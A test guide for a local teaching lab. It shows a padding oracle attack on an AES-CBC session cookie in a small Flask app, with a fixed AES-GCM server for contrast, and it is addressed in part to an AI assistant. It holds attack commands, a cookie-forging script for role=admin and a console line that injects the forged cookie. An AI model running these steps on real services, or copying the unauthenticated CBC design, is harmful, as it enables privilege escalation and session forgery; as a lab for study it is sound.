# Test guide — Padding Oracle on AES-CBC (NoteBox)

> This file is meant for an AI assistant (or a reader) that receives this
> repository and needs to explain **how to test and demo the project live**.
> Every command below is copy-paste ready. Runs **locally only**.

---

## 1. What the project is

NoteBox is a small web app (Flask) that stores the user's identity in an
**encrypted client-side cookie**:

```
session = base64( IV ‖ AES-CBC("user=<name>&role=user") )
```

- The **vulnerable server** (`AES-128-CBC`, port 5000) responds differently
  depending on whether the PKCS#7 padding is valid (HTTP 200) or not (HTTP 403).
  That difference is a **padding oracle**: it lets you, **without the key**,
  decrypt the cookie and then **forge one** with `role=admin`.
- The **fixed server** (`AES-256-GCM`, port 5001) authenticates the message
  (AEAD): any tampering gives the **same** response → no oracle, the attack fails.

Useful layout:

```
code/                    all runnable code
  app/server_vuln.py     vulnerable server  (AES-128-CBC)  :5000
  app/server_fixed.py    fixed server       (AES-256-GCM)  :5001
  attack/padding_oracle.py   the attack (decryption + forge)
  demo.py                full automatic scenario
  Makefile               shortcuts
presentation/            HTML deck + PPTX
```

---

## 2. Requirements

- **Python 3.11 or newer** (`python --version`).
- Local network access (servers run on 127.0.0.1).

---

## 3. Install (once)

All commands run **from the `code/` folder**.

```bash
cd code
python -m venv .venv
```

Activate the environment:

```powershell
# Windows (PowerShell)
.venv\Scripts\Activate.ps1
```

```bash
# macOS / Linux
source .venv/bin/activate
```

Install the dependencies (Flask, cryptography, requests):

```bash
pip install -r requirements.txt
```

> If `make` is available: `make install` does the same.

---

## 4. Easiest path: the automatic demo

A single entry point, nothing to configure. It starts the vulnerable server, runs
the attack (decryption + admin forge), then starts the fixed server and replays
the same attack to show it fails.

```bash
python demo.py
```

Expected result at the end:

```
serveur CBC (vulnerable) : attaque REUSSIE (admin)
serveur GCM (corrige)    : attaque MISE EN ECHEC
```

> The total number of oracle requests (a few thousand) is printed and **varies
> between runs**: that is normal.

Make equivalent: `make demo`.

---

## 5. Try the interface live (browser)

Start the vulnerable server:

```bash
python app/server_vuln.py
```

Then open **http://127.0.0.1:5000** in a browser:

1. Login page → enter a name (e.g. `guest`) → **Se connecter**.
2. Member area: the notes, plus a **Session** panel showing the cookie and its
   decrypted content `user=guest&role=user`.
3. The **admin** area is locked (role `user`).

Stop the server: `Ctrl + C` in its terminal.

---

## 6. Run the attack manually (two terminals)

**Terminal 1** — the vulnerable server:

```bash
python app/server_vuln.py
```

**Terminal 2** — the attack against it:

```bash
python attack/padding_oracle.py --url http://127.0.0.1:5000 --login guest
```

It decrypts the cookie byte by byte, forges a `role=admin` cookie, then verifies
that the protected page returns **HTTP 200** (admin panel served).

Make equivalent (server already running next to it): `make attack`.

---

## 7. See the admin panel **live** in the browser

The server only issues `role=user` cookies. To display the admin panel you must
**forge** a cookie with the attack, then inject it into the browser.

With the vulnerable server running (`python app/server_vuln.py`), create a file
`code/forge_admin.py`:

```python
import sys, base64
sys.path.insert(0, "attack")
from padding_oracle import Oracle, forge, pkcs7_pad

o = Oracle("http://127.0.0.1:5000")
blob = forge(o, pkcs7_pad(b"user=admin&role=admin"), verbose=False)
print(base64.urlsafe_b64encode(blob).decode())
```

Run it (from `code/`) to get the cookie value:

```bash
python forge_admin.py
```

Then, in the browser on http://127.0.0.1:5000, open the console
(**F12 → Console**) and paste (replacing `<VALUE>` with the output above):

```js
document.cookie = "session=<VALUE>; path=/"; location.reload();
```

The page becomes the **admin panel**: the server decrypted
`user=admin&role=admin` from a cookie forged without the key.

---

## 8. The counter-check: the fixed server (AES-GCM)

**Terminal 1** — the fixed server:

```bash
python app/server_fixed.py
```

**Terminal 2** — the same attack, which must **fail**:

```bash
python attack/padding_oracle.py --url http://127.0.0.1:5001 --login guest
```

Expected output: the attack stops at the very first byte ("silent oracle"), no
byte recovered. That is the expected behaviour against an authenticated mode.

Make equivalent: `make fixed` (starts the fixed server on :5001).

---

## 9. Check the logic without a server (self-test)

```bash
python attack/padding_oracle.py --self-test
```

Make equivalent: `make selftest`.

---

## 10. `make` shortcuts (if available)

```
make install   install the dependencies
make vuln      start the vulnerable server   (:5000)
make fixed      start the fixed server        (:5001)
make attack    attack the already-running vulnerable server
make demo      full end-to-end scenario  (recommended)
make selftest  check the logic without a server
```

---

## 11. The slide deck (optional)

Open `presentation/padding-oracle-deck.html` directly in a browser. `F` =
fullscreen, `N` = speaker notes, arrows / click = advance, right-click = back.
(PowerPoint version: `presentation/padding-oracle-soutenance.pptx`.)

---

## 12. Security reminder

This repository is a **local lab**. The vulnerable server deliberately exposes a
padding oracle: never deploy it or expose it on a network. The accounts, notes
and cookies are fictional.
